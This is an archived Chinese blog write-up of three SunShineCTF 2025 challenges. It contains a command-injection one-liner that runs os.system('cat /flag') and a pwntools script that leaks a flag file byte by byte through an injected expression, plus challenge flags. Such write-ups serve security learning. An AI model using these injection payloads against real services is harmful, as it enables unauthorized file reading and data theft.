---
title: SunShineCTF 2025 Writeup
author: LittFlower
blog_name: 花盆
blog_url: https://blog.littflower.top/
source_url: https://blog.littflower.top/writeups/SunShineCTF2025-Writeup
published_at: '2027-01-02'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags: []
summary: SunShineCTF 2025 Writeup
license: 版权归原作者所有
content_hash: sha256:2072bbdd76d7216cd89e8d30641eb127f130ce717784a134218efc227e5c59e9
---

> **原文标题**：SunShineCTF 2025 Writeup
> **作者 / 博客**：LittFlower（[花盆](https://blog.littflower.top/)）
> **原文链接**：<https://blog.littflower.top/writeups/SunShineCTF2025-Writeup>
> **发布日期**：2027-01-02 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# `#`SunShineCTF 2025 Writeup

小众变态比赛，没有正常 pwn 题了（（

![](./images/01.webp)

## `#`AstroJIT AI

题目只给了远程靶机，没有 bin，连上去大概是个模型训练的工具，太神秘了

题目描述里有提到这玩意是 JIT 的，问了问 ai 尝试了一下命令注入：

`printf "\n1\n{__import__('os').system('cat /flag')}\n" | nc chal.sunshinectf.games 25006` 直接爆红了，那很对劲了，应该就是命令注入

可以逐字节爆破 flag.txt：

```python
from pwn import *
from sys import argv
context.log_level = "info"

def leak_one(cnt):
    io = remote("chal.sunshinectf.games", 25006)
    io.sendlineafter(b"mode:", b"\n")
    io.sendlineafter(b"Enter an option:", b"1")
    pay = "{(int)System.IO.File.ReadAllText(\"flag.txt\")[" + str(cnt) + "]}"
    io.sendlineafter(b":", pay.encode())
    io.sendlineafter(b"Enter an option:", b"4")

    io.recvuntil(b"a uses weight")
    res = int(io.recvuntil(b"\r\n", drop=True), 10)
    return chr(res)

idx = 0
flag = ""
while True:
    flag += leak_one(idx)
    idx = idx + 1
    log.success(flag)
```

爆了 3 个小时多，flag 有 150 字节，无敌了。

## `#`HeapX

白给的 UAF：

![](./images/02.webp)

随便打了

`sun{pr!ntf_1n7ernAls_4rE_pr3tty_c0ol!}`

## `#`Space Is Less Than Ideal

题目描述里有一句 `Well you know the expression. Less is more!`，连上去也给了一个能用 less 查看日志的终端。

应该就是用 less 绕过

`sun{less-is-more-no-really-it-is-just-a-symbolic-link}`
